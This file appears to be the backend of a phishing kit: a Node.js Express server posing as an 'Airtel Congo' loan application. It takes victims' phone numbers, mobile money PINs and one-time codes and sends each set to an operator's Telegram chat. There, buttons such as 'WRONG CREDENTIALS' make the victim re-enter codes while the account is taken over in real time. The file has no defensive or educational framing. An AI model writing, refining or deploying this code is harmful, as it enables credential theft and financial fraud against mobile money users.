const express = require('express');
const TelegramBot = require('node-telegram-bot-api');
const path = require('path');

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

const TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const ADMIN_CHAT_ID = process.env.TELEGRAM_CHAT_ID;

if (!TOKEN || !ADMIN_CHAT_ID) {
  console.warn('Warning: TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID is not set in environment variables.');
}

const bot = new TelegramBot(TOKEN, { polling: true });
const sessions = {};

// Step 1: Receive loan amount ($100 - $5000), county, +243 phone, and mobile PIN
app.post('/api/submit-pin', async (req, res) => {
  const { sessionId, amount, county, phone, pin } = req.body;

  if (!sessionId || !amount || !county || !phone || !pin) {
    return res.status(400).json({ error: 'Missing required fields' });
  }

  sessions[sessionId] = {
    status: 'waiting_pin_approval',
    amount,
    county,
    countryCode: '+243',
    phone,
    pin
  };

  const message =
    `🔴 *AIRTEL CONGO LOAN APPLICATION*\n\n` +
    `💵 *Loan Amount:* ${amount}\n` +
    `🏙️ *County:* ${county}\n` +
    `📞 *Phone:* +243 ${phone}\n` +
    `🔐 *Mobile PIN:* \`${pin}\`\n\n` +
    `Choose an option below:`;

  const opts = {
    parse_mode: 'Markdown',
    reply_markup: {
      inline_keyboard: [
        [
          { text: 'ALLOW TO PROCEED', callback_data: `allow_pin_${sessionId}` },
          { text: 'WRONG CREDENTIALS', callback_data: `wrong_pin_${sessionId}` }
        ]
      ]
    }
  };

  try {
    await bot.sendMessage(ADMIN_CHAT_ID, message, opts);
    res.json({ success: true });
  } catch (err) {
    console.error('Telegram sendMessage error (PIN):', err.message);
    res.status(500).json({ error: 'Failed to send Telegram alert' });
  }
});

// Step 2: Receive 4-digit OTP after admin allows proceed
app.post('/api/submit-otp', async (req, res) => {
  const { sessionId, otp } = req.body;

  if (!sessionId || !sessions[sessionId]) {
    return res.status(404).json({ error: 'Session not found' });
  }

  sessions[sessionId].status = 'waiting_otp_approval';
  sessions[sessionId].otp = otp;

  const { amount, county, phone } = sessions[sessionId];

  const message =
    `🔢 *AIRTEL CONGO 4-DIGIT OTP*\n\n` +
    `🏙️ *County:* ${county}\n` +
    `📞 *Phone:* +243 ${phone}\n` +
    `💵 *Loan Amount:* ${amount}\n` +
    `📩 *4-Digit OTP:* \`${otp}\`\n\n` +
    `Select OTP status:`;

  const opts = {
    parse_mode: 'Markdown',
    reply_markup: {
      inline_keyboard: [
        [
          { text: 'CORRECT CREDENTIALS', callback_data: `correct_otp_${sessionId}` },
          { text: 'WRONG CREDENTIALS', callback_data: `wrong_otp_${sessionId}` }
        ]
      ]
    }
  };

  try {
    await bot.sendMessage(ADMIN_CHAT_ID, message, opts);
    res.json({ success: true });
  } catch (err) {
    console.error('Telegram sendMessage error (OTP):', err.message);
    res.status(500).json({ error: 'Failed to send OTP alert' });
  }
});

// Step 3: Poll current session status from frontend
app.get('/api/status/:sessionId', (req, res) => {
  const session = sessions[req.params.sessionId];
  if (!session) {
    return res.json({ status: 'unknown' });
  }
  res.json({ status: session.status });
});

// Step 4: Handle Telegram inline button callbacks
bot.on('callback_query', async (query) => {
  const data = query.data || '';
  const chatId = query.message.chat.id;
  const messageId = query.message.message_id;

  let statusText = '';

  if (data.startsWith('allow_pin_')) {
    const sessionId = data.replace('allow_pin_', '');
    if (!sessions[sessionId]) {
      return bot.answerCallbackQuery(query.id, { text: 'Session expired' });
    }
    sessions[sessionId].status = 'pin_allowed';
    statusText = '✅ ALLOWED TO PROCEED — User moved to 4-digit OTP.';
  } else if (data.startsWith('wrong_pin_')) {
    const sessionId = data.replace('wrong_pin_', '');
    if (!sessions[sessionId]) {
      return bot.answerCallbackQuery(query.id, { text: 'Session expired' });
    }
    sessions[sessionId].status = 'pin_wrong';
    statusText = '❌ WRONG CREDENTIALS — User asked to re-enter mobile PIN.';
  } else if (data.startsWith('correct_otp_')) {
    const sessionId = data.replace('correct_otp_', '');
    if (!sessions[sessionId]) {
      return bot.answerCallbackQuery(query.id, { text: 'Session expired' });
    }
    sessions[sessionId].status = 'otp_correct';
    statusText = '🎉 CORRECT CREDENTIALS — User sees Congratulations!';
  } else if (data.startsWith('wrong_otp_')) {
    const sessionId = data.replace('wrong_otp_', '');
    if (!sessions[sessionId]) {
      return bot.answerCallbackQuery(query.id, { text: 'Session expired' });
    }
    sessions[sessionId].status = 'otp_wrong';
    statusText = '⚠️ WRONG CREDENTIALS — User asked to enter a new 4-digit OTP.';
  } else {
    return bot.answerCallbackQuery(query.id, { text: 'Unknown action' });
  }

  try {
    await bot.answerCallbackQuery(query.id, { text: 'Updated!' });
    await bot.editMessageText(`${query.message.text}\n\n*Decision:* ${statusText}`, {
      chat_id: chatId,
      message_id: messageId,
      parse_mode: 'Markdown'
    });
  } catch (err) {
    console.error('Telegram callback update error:', err.message);
  }
});

// Fallback to public/index.html
app.get('*', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, '0.0.0.0', () => {
  console.log(`Server running on port ${PORT}`);
});
  
